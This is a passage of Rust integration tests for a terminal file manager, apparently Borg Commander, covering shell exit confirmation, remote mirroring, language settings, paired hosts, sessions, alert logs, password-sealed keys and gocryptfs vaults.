    Ok(())
}

#[test]
fn shell_exit_confirmation_preserves_the_current_shell_when_declined() -> Result<()> {
    for (shell, _) in Shell::available() {
        let fixture = fixture()?;
        fixture.configure("return-to-panels = false\n")?;
        let mut app = start_with(&fixture, &format!("exit-confirm-{}", shell.program()), shell)?;
        let command =
            if shell == Shell::Fish { "set --global keep_exit alive; cd alpha" } else { "keep_exit=alive; cd alpha" };
        app.send(command)?.send(keys::enter())?;
        app.wait_until("shell ready before exit", |screen| {
            screen.cursor().is_some_and(|(_, row)| screen.lines()[usize::from(row)].trim() == "$")
        })?;
        app.send("exit")?.send(keys::enter())?;
        app.wait_text("No keeps the current shell running.")?;
        app.send(keys::enter())?;
        app.wait_gone("No keeps the current shell running.")?;
        app.wait_until("same shell resumes after No", |screen| {
            screen.cursor().is_some_and(|(_, row)| screen.lines()[usize::from(row)].trim() == "$")
        })?;
        let nested = if shell == Shell::Fish { "fish -c 'exit 0'" } else { "(exit 0)" };
        app.send(format!(
            "{nested}; bash -c 'exit 0'; printf '%s' \"$keep_exit\" > \"$HOME/kept-exit\"; pwd > \"$HOME/kept-cwd\""
        ))?
        .send(keys::enter())?;
        app.wait_until("variables and cwd survive; nested exits do not ask", |_| {
            fs::read(fixture.home().join("kept-exit")).is_ok_and(|data| data == b"alive")
                && fixture.home().join("kept-cwd").exists()
        })?;
        let cwd = fs::read_to_string(fixture.home().join("kept-cwd"))?;
        ensure!(Path::new(cwd.trim()).canonicalize()? == fixture.work().join("alpha").canonicalize()?);
        app.wait_until("shell ready before accepting exit", |screen| {
            screen.cursor().is_some_and(|(_, row)| screen.lines()[usize::from(row)].trim() == "$")
        })?;
        app.send("exit")?.send(keys::enter())?;
        app.wait_text("No keeps the current shell running.")?;
        app.send("y")?;
        ensure!(app.wait_exit()?.success());
    }
    Ok(())
}

#[test]
fn mirror_handoffs_and_disconnects_work_without_terminal_cursor_replies() -> Result<()> {
    let relay = relay()?;
    let host = fixture()?;
    host.configure(&format!("relay = \"{relay}\"\n"))?;
    let mut remote = Session::builder(BORG, &host).size(130, 34).label("mirror-handoff-host").spawn()?;
    remote.wait_text(READY)?;
    let (computer, name) = pair_computer(&mut remote, &host)?;
    let client = fixture()?;
    client.configure(&format!("relay = \"{relay}\"\n[plugins]\nagent-cloud = false\n"))?;
    fs::create_dir_all(client.state().join("link"))?;
    for file in COMPUTER_FILES {
        fs::copy(computer.join("link").join(file), client.state().join("link").join(file))?;
    }
    let mut local =
        Session::builder(BORG, &client).size(150, 36).terminal_replies(false).label("mirror-handoff-client").spawn()?;
    local.wait_text(READY)?;
    for _ in 0..3 {
        local.send(keys::alt(KeyCode::Char('h')))?;
        local.wait_text(&format!("Host {name} · Default"))?;
        local.send("m")?;
        local.wait_text("REMOTE MIRROR - CONTROL")?;
        local.send(keys::f(1))?;
        local.wait_text("Remote access to this borg")?;
        local.send(keys::esc())?;
        local.wait_gone("Remote access to this borg")?;
        local.send(keys::ctrl('g'))?;
        local.wait_until("local panels after mirror without cursor replies", |screen| {
            panels_ready(screen) && !screen.contains("REMOTE MIRROR")
        })?;
        local.send(keys::f(1))?;
        local.wait_text("Remote access to this borg")?;
        local.send(keys::esc())?;
        local.wait_gone("Remote access to this borg")?;
    }
    local.send(keys::alt(KeyCode::Char('h')))?;
    local.wait_text(&format!("Host {name} · Default"))?;
    local.send("m")?;
    local.wait_text("REMOTE MIRROR - CONTROL")?;
    remote.send(keys::f(10))?.send("y")?;
    ensure!(remote.wait_exit()?.success());
    local.wait_text("RECONNECTING")?;
    local.send(keys::ctrl('g'))?;
    local.wait_until("local panels after leaving a mirror that waits for its host", |screen| {
        panels_ready(screen) && !screen.contains("REMOTE MIRROR")
    })?;
    let shown = local.wait_text("notes.txt")?;
    let (x, y) = shown.find("notes.txt").context("local file on screen")?;
    local.send(mouse(0, x, y))?;
    local.wait_until("mouse still selects local files after mirror", |screen| highlighted(screen, "notes.txt"))?;
    local.send("echo handoff-ready")?;
    local
        .wait_until("local command line works after mirror", |screen| prompt(screen).contains("echo handoff-ready"))?;
    local.send(keys::ctrl('u'))?;
    local.send(keys::f(10))?.send("y")?;
    ensure!(local.wait_exit()?.success());
    Ok(())
}

#[test]
fn a_saved_language_can_be_changed_from_options_and_is_restored() -> Result<()> {
    let fixture = fixture()?;
    fixture.configure("language = \"es\"\n")?;
    let mut app = Session::builder(BORG, &fixture).label("language").spawn()?;
    app.wait_text("4 elementos")?;
    app.wait_text("Salir")?;
    app.send(keys::f(9))?;
    for _ in 0..4 {
        app.send(keys::right())?;
    }
    app.wait_text("Idioma…")?;
    for _ in 0..3 {
        app.send(keys::down())?;
    }
    app.send(keys::enter())?;
    app.wait_text("Português (Portugal)")?;
    for _ in 0..3 {
        app.send(keys::up())?;
    }
    app.send(keys::enter())?;
    app.wait_text("Quit")?;
    app.wait_until("language saved", |_| {
        fs::read_to_string(fixture.config().join("config.toml")).is_ok_and(|text| text.contains("language = \"en\""))
    })?;
    app.send(keys::f(10))?;
    app.wait_text("Quit Borg Commander?")?;
    app.send("y")?;
    ensure!(app.wait_exit()?.success(), "non-zero exit");
    let mut reopened = start(&fixture, "language-restored")?;
    reopened.wait_text("Quit")?;
    Ok(())
}

#[test]
fn an_unavailable_host_can_be_forgotten_without_contacting_it_or_changing_the_client_key() -> Result<()> {
    let fixture = fixture()?;
    fixture.configure("[plugins]\nagent-cloud = false\n")?;
    let link = fixture.state().join("link");
    fs::create_dir_all(&link)?;
    let key = link.join("key");
    borg_link::Identity::load_or_create(&key)?;
    let saved_key = fs::read(&key)?;
    let servers = link.join("servers.json");
    fs::write(
        &servers,
        serde_json::to_vec(&serde_json::json!([{
            "name":"offline-lab", "relay":"ws://127.0.0.1:1", "key":borg_link::hex(&[7;32])
        }]))?,
    )?;
    let mut app = start(&fixture, "forget-offline-host")?;
    app.send(keys::alt(KeyCode::Char('h')))?;
    app.wait_text("Host offline-lab")?;
    app.wait_text("Unavailable:")?;
    app.send("m")?;
    app.wait_text("No session is available on offline-lab")?;
    app.wait_text("R: refresh  F8: forget host")?;
    app.send(keys::f(8))?;
    app.wait_text("Forget paired host")?;
    app.send(keys::enter())?;
    app.wait_gone("Forget paired host")?;
    let kept: Vec<serde_json::Value> = serde_json::from_slice(&fs::read(&servers)?)?;
    ensure!(kept.len() == 1, "No is the default and must preserve the pairing");
    app.send(keys::f(8))?;
    app.wait_text("Forget paired host")?;
    app.send("y")?;
    app.wait_text("No paired hosts")?;
    let removed: Vec<serde_json::Value> = serde_json::from_slice(&fs::read(&servers)?)?;
    ensure!(removed.is_empty());
    ensure!(fs::read(&key)? == saved_key, "forgetting a host must preserve this client's identity");
    app.send(keys::esc())?;
    app.wait_gone("Remote colony")?;
    app.send(keys::f(10))?;
    app.wait_text("Quit Borg Commander?")?;
    app.send("y")?;
    ensure!(app.wait_exit()?.success());
    let mut restored = start(&fixture, "forgotten-host-stays-forgotten")?;
    restored.send(keys::alt(KeyCode::Char('h')))?;
    restored.wait_text("No paired hosts")?;
    restored.send(keys::esc())?;
    restored.wait_gone("Remote colony")?;
    restored.send(keys::f(10))?;
    restored.wait_text("Quit Borg Commander?")?;
    restored.send("y")?;
    ensure!(restored.wait_exit()?.success());
    Ok(())
}

const START_WINDOW_ABOUT: &str = "A session is a saved workspace";

fn session_chosen(screen: &Snapshot, name: &str) -> bool {
    match (screen.style_of(name), screen.style_of(START_WINDOW_ABOUT)) {
        (Some(row), Some(about)) => row.bg != about.bg,
        _ => false,
    }
}

/// With several named sessions, `borg` opens the start window. It marks the session another
/// terminal has open, refuses to open or remove that one, removes an old one only after a
/// confirmation that starts on No, and keeps the files on the machine.
#[test]
fn the_start_window_marks_open_sessions_and_removes_an_old_one_after_asking() -> Result<()> {
    const OLD: &str = "0123456789abcdef0123456789abcdef";
    const WORK: &str = "fedcba9876543210fedcba9876543210";
    let fixture = fixture()?;
    let now = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH)?.as_secs();
    let registry = serde_json::json!([
        {"id": "default", "name": "Default", "last_opened": now - 3_600},
        {"id": OLD, "name": "Old", "last_opened": 1_717_200_000_u64},
        {"id": WORK, "name": "Work", "last_opened": now - 60},
    ]);
    fs::create_dir_all(fixture.state())?;
    fs::write(fixture.state().join("sessions.json"), serde_json::to_vec(&registry)?)?;
    let old = fixture.state().join("sessions").join(OLD);
    fs::create_dir_all(&old)?;
    fs::write(old.join("terminal.ansi"), b"old history")?;
    fs::write(fixture.home().join("keep.txt"), b"keep")?;

    let mut work = Session::builder(BORG, &fixture).args(&["--session", "Work"]).label("start-window-work").spawn()?;
    work.wait_text(READY)?;
    let mut window = Session::builder(BORG, &fixture).size(100, 30).label("start-window").spawn()?;
    window.wait_text(START_WINDOW_ABOUT)?;
    window.wait_text("● Open in another terminal")?;
    window.wait_text("2024-06-01")?;

    window.send(keys::up())?;
    window.send(keys::enter())?.wait_text("\"Work\" is open in another terminal.")?;
    window.send(keys::f(8))?.wait_text("Quit Borg there before removing it.")?;

    window.send(keys::key(KeyCode::End))?.send(keys::f(8))?.wait_text("Remove session \"Old\"?")?;
    window.send(keys::enter())?.wait_gone("Remove session \"Old\"?")?;
    ensure!(old.exists(), "Enter takes No and keeps the session");
    window.send(keys::f(8))?.wait_text("Remove session \"Old\"?")?;
    window.send("y")?.wait_text("Session \"Old\" removed.")?;
    ensure!(!old.exists(), "removal deletes the saved state");
    ensure!(holds(&fixture.home().join("keep.txt"), "keep"), "files on the machine stay");
    let registry = fs::read_to_string(fixture.state().join("sessions.json"))?;
    ensure!(!registry.contains(OLD) && registry.contains(WORK));

    window.send(keys::key(KeyCode::End))?.send(keys::enter())?.wait_text(READY)?;
    for borg in [&mut window, &mut work] {
        borg.send(keys::f(10))?.send("y")?;
        ensure!(borg.wait_exit()?.success());
    }
    Ok(())
}

/// While the background service runs, the start window says that it keeps each session running
/// and leaves those sessions in place.
#[test]
fn the_start_window_names_the_sessions_the_background_service_keeps_running() -> Result<()> {
    const KEPT: &str = "● Kept running by the service";
    const SPARE: &str = "Spare";
    const DEFAULT: &str = "Default";
    let fixture = fixture()?;
    let made = std::process::Command::new(BORG)
        .args(["sessions", "create", SPARE])
        .env("BORG_STATE_DIR", fixture.state())
        .output()?;
    ensure!(made.status.success(), "{}", String::from_utf8_lossy(&made.stderr));
    for name in [SPARE, DEFAULT] {
        service_command(&fixture, &["keep", name])?;
    }
    let _service = Session::builder(BORG, &fixture).args(&["service", "run"]).label("start-window-service").spawn()?;
    let mut window = Session::builder(BORG, &fixture).size(100, 30).label("start-window-service-client").spawn()?;
    let listed =
        window.wait_until("both sessions kept by the service", |screen| screen.text().matches(KEPT).count() == 2)?;
    let row = |name| listed.find(name).map(|(_, y)| y);
    let toward_spare = if row(SPARE) < row(DEFAULT) { KeyCode::Home } else { KeyCode::End };
    window.send(keys::key(toward_spare))?.wait_until("Spare chosen", |screen| session_chosen(screen, SPARE))?;
    window.send(keys::f(8))?.wait_text(&format!("keeps \"{SPARE}\" running."))?;
    let registry = fs::read_to_string(fixture.state().join("sessions.json"))?;
    ensure!(registry.contains(SPARE), "the service's session stays");
    window.send(keys::esc())?;
    ensure!(window.wait_exit()?.success(), "Esc quits without opening a session");
    Ok(())
}

/// An alert log Borg cannot read, such as one an older Borg let grow past what it reads back,
/// is kept whole under a name of its own when the Alerts page opens. The page says where, and
/// opening it again leaves both files as they are.
#[test]
fn the_alerts_page_keeps_a_log_borg_cannot_read_and_says_where() -> Result<()> {
    const DAMAGED: &str = "{\"alerts\":[{\"id\":1,";
    const WIDE: (u16, u16) = (120, 40);
    let fixture = fixture()?;
    let state = fixture.state();
    fs::create_dir_all(&state)?;
    fs::write(state.join(borg_core::ALERT_LOG), DAMAGED)?;
    let mut app = Session::builder(BORG, &fixture).size(WIDE.0, WIDE.1).label("alerts-kept-aside").spawn()?;
    app.wait_text(READY)?;
    let open = keys::alt(KeyCode::Char('l'));
    app.send(&open)?.wait_text("could not read the alert log")?;
    let aside = state.join(borg_core::ALERT_LOG_ASIDE);
    ensure!(holds(&aside, DAMAGED), "the log Borg could not read is kept whole");
    let log = fs::read_to_string(state.join(borg_core::ALERT_LOG))?;
    ensure!(log.contains(borg_core::ALERT_LOG_ASIDE), "the new log says where the old one went: {log}");

    app.send(keys::esc())?.wait_until("the page closed", |s| !s.text().contains("could not read"))?;
    app.send(&open)?.wait_text("could not read the alert log")?;
    ensure!(holds(&aside, DAMAGED), "opening the page again leaves the kept log alone");
    ensure!(fs::read_to_string(state.join(borg_core::ALERT_LOG))? == log, "and the new log too");
    app.send(keys::esc())?.send(keys::f(10))?.send("y")?;
    ensure!(app.wait_exit()?.success());
    Ok(())
}

#[cfg(target_os = "linux")]
fn sealed_borg(home: &Path, args: &[&str], input: Option<&str>) -> Result<std::process::Output> {
    use std::process::Stdio;
    let mut child = std::process::Command::new(BORG)
        .args(args)
        .env("HOME", home)
        .env("BORG_LANGUAGE", "en")
        .env_remove("BORG_STATE_DIR")
        .env_remove("XDG_STATE_HOME")
        .stdin(if input.is_some() { Stdio::piped() } else { Stdio::null() })
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()?;
    if let Some(input) = input {
        child.stdin.take().context("borg's input")?.write_all(input.as_bytes())?;
    }
    Ok(child.wait_with_output()?)
}

#[cfg(target_os = "linux")]
fn said(output: &std::process::Output) -> String {
    format!("{}{}", String::from_utf8_lossy(&output.stdout), String::from_utf8_lossy(&output.stderr))
}

#[cfg(target_os = "linux")]
struct LockWhenDone(PathBuf);

#[cfg(target_os = "linux")]
impl Drop for LockWhenDone {
    fn drop(&mut self) {
        sealed_borg(&self.0, &["lock"], None).ok();
    }
}

#[cfg(target_os = "linux")]
#[test]
fn borg_unlock_seals_the_computer_key_behind_a_password_and_borg_lock_locks_it() -> Result<()> {
    use std::os::unix::fs::{DirBuilderExt, OpenOptionsExt, PermissionsExt};
    const PASSWORD: &str = "rain cobalt ladder fern";
    let home = tempfile::tempdir()?;
    let _locked = LockWhenDone(home.path().to_path_buf());
    let link = home.path().join(".local/state/borg-commander/link");
    std::fs::DirBuilder::new().recursive(true).mode(0o700).create(&link)?;
    let first = borg_link::Identity::generate();
    let plain = link.join("computer-key");
    let mut file = std::fs::OpenOptions::new().write(true).create_new(true).mode(0o600).open(&plain)?;
    file.write_all(format!("{}\n", first.to_text()).as_bytes())?;
    drop(file);

    let refused = sealed_borg(home.path(), &["pair", "--new-key"], None)?;
    ensure!(!refused.status.success() && said(&refused).contains("has no password yet"), "{}", said(&refused));
    ensure!(plain.exists(), "the plain key stays until a password seals it");

    let mismatch = sealed_borg(home.path(), &["unlock"], Some(&format!("{PASSWORD}\nsomething else\n")))?;
    ensure!(!mismatch.status.success() && said(&mismatch).contains("passwords differ"), "{}", said(&mismatch));

    let typed = format!("{PASSWORD}\n{PASSWORD}\n");
    let sealed = sealed_borg(home.path(), &["unlock"], Some(&typed))?;
    ensure!(sealed.status.success(), "{}", said(&sealed));
    ensure!(said(&sealed).contains("Four random words") && said(&sealed).contains("is unlocked until 12 hours"));
    ensure!(!plain.exists(), "sealing removes the plain key");
    let sealed_file = link.join("computer-key.sealed");
    ensure!(std::fs::metadata(&sealed_file)?.permissions().mode() & 0o777 == 0o600);
    let text = std::fs::read_to_string(&sealed_file)?;
    ensure!(!text.contains(&first.to_text()), "the sealed file holds no key in the clear");

    let renewed = sealed_borg(home.path(), &["pair", "--new-key"], None)?;
    ensure!(renewed.status.success() && said(&renewed).contains("has a new key"), "{}", said(&renewed));
    ensure!(std::fs::read_to_string(&sealed_file)? != text, "the new key is sealed in the same file");

    let locked = sealed_borg(home.path(), &["lock"], None)?;
    ensure!(locked.status.success() && said(&locked).contains("key is locked"), "{}", said(&locked));
    let again = sealed_borg(home.path(), &["lock"], None)?;
    ensure!(said(&again).contains("was not unlocked"), "{}", said(&again));
    let waiting = sealed_borg(home.path(), &["pair", "--new-key"], None)?;
    ensure!(!waiting.status.success() && said(&waiting).contains("Run borg unlock"), "{}", said(&waiting));

    let wrong = sealed_borg(home.path(), &["unlock"], Some("rain\ncobalt\nladder\n"))?;
    ensure!(!wrong.status.success() && said(&wrong).contains("stays locked after 3 tries"), "{}", said(&wrong));
    ensure!(said(&wrong).matches("does not unlock").count() == 3, "{}", said(&wrong));

    let opened = sealed_borg(home.path(), &["unlock"], Some(&format!("{PASSWORD}\n")))?;
    ensure!(opened.status.success() && said(&opened).contains("is unlocked"), "{}", said(&opened));
    let used = sealed_borg(home.path(), &["pair", "--new-key"], None)?;
    ensure!(used.status.success(), "an unlocked key works without a terminal: {}", said(&used));
    Ok(())
}

const VAULT_PASSWORD: &str = "rain cobalt";
const VAULT_FILE: &str = "tax.txt";
const VAULT_BADGE: &str = "Papers · vault";
const VAULT_ASKS: &str = "Password for the vault Papers";
const KEY_GROUPS: usize = 8;
const KEY_GROUP_DIGITS: usize = 8;

fn gocryptfs(args: &[&std::ffi::OsStr], input: &str) -> Result<()> {
    let mut child = std::process::Command::new("gocryptfs")
        .args(args)
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn()
        .context("starting gocryptfs")?;
    child.stdin.take().context("gocryptfs input")?.write_all(input.as_bytes())?;
    ensure!(child.wait()?.success(), "gocryptfs {args:?} failed");
    Ok(())
}

fn unmount(point: &Path) -> Result<()> {
    let status = std::process::Command::new("fusermount3").arg("-u").arg(point).status()?;
    ensure!(status.success(), "unmounting {}", point.display());
    Ok(())
}

/// Whether gocryptfs is 2.5 or newer, the first that keeps a master key given at -init.
fn gocryptfs_keeps_given_key() -> Result<bool> {
    let output = std::process::Command::new("gocryptfs").arg("-version").output()?;
    let printed = String::from_utf8_lossy(&output.stdout).into_owned();
    let shown = printed.split_whitespace().nth(1).context("gocryptfs version")?;
    let mut parts = shown.trim_start_matches('v').trim_end_matches(';').split('.');
    let major: u32 = parts.next().context("major version")?.parse()?;
    let minor: u32 =
        parts.next().context("minor version")?.chars().take_while(char::is_ascii_digit).collect::<String>().parse()?;
    Ok((major, minor) >= (2, 5))
}

fn gocryptfs_mounts() -> Result<usize> {
    Ok(fs::read_to_string("/proc/self/mountinfo")?.lines().filter(|line| line.contains(" fuse.gocryptfs ")).count())
}

fn recovery_key(snapshot: &Snapshot) -> Option<String> {
    let hex_group = |group: &str| group.len() == KEY_GROUP_DIGITS && group.chars().all(|c| c.is_ascii_hexdigit());
    let key: String = snapshot
        .lines()
        .iter()
        .flat_map(|line| line.split_whitespace().map(str::to_owned).collect::<Vec<_>>())
        .filter(|word| word.split('-').filter(|group| !group.is_empty()).all(hex_group) && word.contains('-'))
        .collect();
    (key.split('-').filter(|group| hex_group(group)).count() == KEY_GROUPS).then_some(key)
}

/// A vault in the fixture's work folder holding one file, made with gocryptfs itself.
fn vault_fixture() -> Result<Fixture> {
    let fixture = Fixture::new()?;
    let cipher = fixture.dir("Papers")?;
    gocryptfs(&["-init".as_ref(), "-q".as_ref(), "--".as_ref(), cipher.as_os_str()], &format!("{VAULT_PASSWORD}\n"))?;
    let plain = fixture.root().join("plain");
    fs::create_dir(&plain)?;
    gocryptfs(&["-q".as_ref(), "--".as_ref(), cipher.as_os_str(), plain.as_os_str()], &format!("{VAULT_PASSWORD}\n"))?;
    fs::write(plain.join(VAULT_FILE), "secret figures\n")?;
    unmount(&plain)?;
    Ok(fixture)
}

#[test]
#[ignore = "needs gocryptfs and FUSE; runs in a Linux container"]
fn a_vault_opens_with_its_password_stays_open_outside_and_closes_from_the_encryption_menu() -> Result<()> {
    let fixture = vault_fixture()?;
    let mut app = Session::builder(BORG, &fixture).label("vault").spawn()?;
    app.wait_text("1 item")?;
    app.send(keys::down())?.send(keys::enter())?;
    app.wait_text(VAULT_ASKS)?;
    app.send("not it")?.send(keys::enter())?;
    app.wait_text("That password does not open the vault Papers")?;
    app.send(VAULT_PASSWORD)?;
    let typed = app.settle()?;
    ensure!(!typed.contains(VAULT_PASSWORD), "the password must stay hidden\n{}", typed.text());
    app.send(keys::enter())?;
    let inside = app.wait_text(VAULT_FILE)?;
    ensure!(inside.contains(VAULT_BADGE), "the panel names the vault\n{}", inside.text());
    ensure!(gocryptfs_mounts()? == 1, "one vault is mounted");

    app.send(keys::enter())?;
    app.wait_gone(VAULT_FILE)?;
    ensure!(gocryptfs_mounts()? == 1, "leaving the vault keeps it open");
    app.send(keys::enter())?;
    let again = app.wait_text(VAULT_FILE)?;
    ensure!(!again.contains(VAULT_ASKS), "an open vault needs no password");

    choose(&mut app, ENCRYPTION_MENU, "Close vault")?;
    app.wait_text("The vault Papers is closed.")?;
    app.wait_gone(VAULT_FILE)?;
    ensure!(gocryptfs_mounts()? == 0, "closing unmounts the vault");
    let vaults = fixture.runtime().join("borg-commander").join("vaults");
    ensure!(fs::read_dir(&vaults)?.next().is_none(), "the mount folder is gone");
    Ok(())
}

#[test]
#[ignore = "needs gocryptfs and FUSE; runs in a Linux container"]
fn a_vault_created_in_borg_opens_with_the_recovery_key_it_showed() -> Result<()> {
    let fixture = Fixture::new()?;
    fixture.file("notes.txt", "hello\n")?;
    let mut app = Session::builder(BORG, &fixture).label("vault-create").spawn()?;
    app.wait_text("1 item")?;
    choose(&mut app, ENCRYPTION_MENU, "Create vault…")?;
    app.wait_text("Name of the new vault in this folder")?;
    app.send("Papers")?.send(keys::enter())?;
    app.wait_text(VAULT_ASKS)?;
    app.send(VAULT_PASSWORD)?.send(keys::enter())?;
    app.wait_text("The same password again")?;
    app.send(VAULT_PASSWORD)?.send(keys::enter())?;
    if !gocryptfs_keeps_given_key()? {
        app.wait_text("Creating a vault needs gocryptfs 2.5 or newer")?;
        ensure!(!fixture.work().join("Papers").exists(), "an old gocryptfs leaves nothing behind");
        return Ok(());
    }
    let shown = app.wait_text("Recovery key")?;
    let key = recovery_key(&shown).with_context(|| format!("no recovery key on screen\n{}", shown.text()))?;
    app.send(keys::enter())?;
    app.wait_text("type its last group")?;
    let last = key.rsplit('-').next().unwrap_or_default().to_owned();
    app.send(&last)?.send(keys::enter())?;
    let inside = app.wait_gone("Recovery key")?;
    ensure!(inside.contains(VAULT_BADGE), "the new vault is open\n{}", inside.text());

    choose(&mut app, ENCRYPTION_MENU, "Close vault")?;
    app.wait_text("The vault Papers is closed.")?;
    ensure!(gocryptfs_mounts()? == 0, "closing unmounts the vault");

    let cipher = fixture.work().join("Papers");
    let plain = fixture.root().join("plain");
    fs::create_dir(&plain)?;
    let args = ["-q".as_ref(), "-masterkey=stdin".as_ref(), "--".as_ref(), cipher.as_os_str(), plain.as_os_str()];
    gocryptfs(&args, &format!("{key}\n"))?;
    let opened = fs::read_dir(&plain)?.count();
    unmount(&plain)?;
    ensure!(opened == 0, "the recovery key opens the new, empty vault");
    Ok(())
}
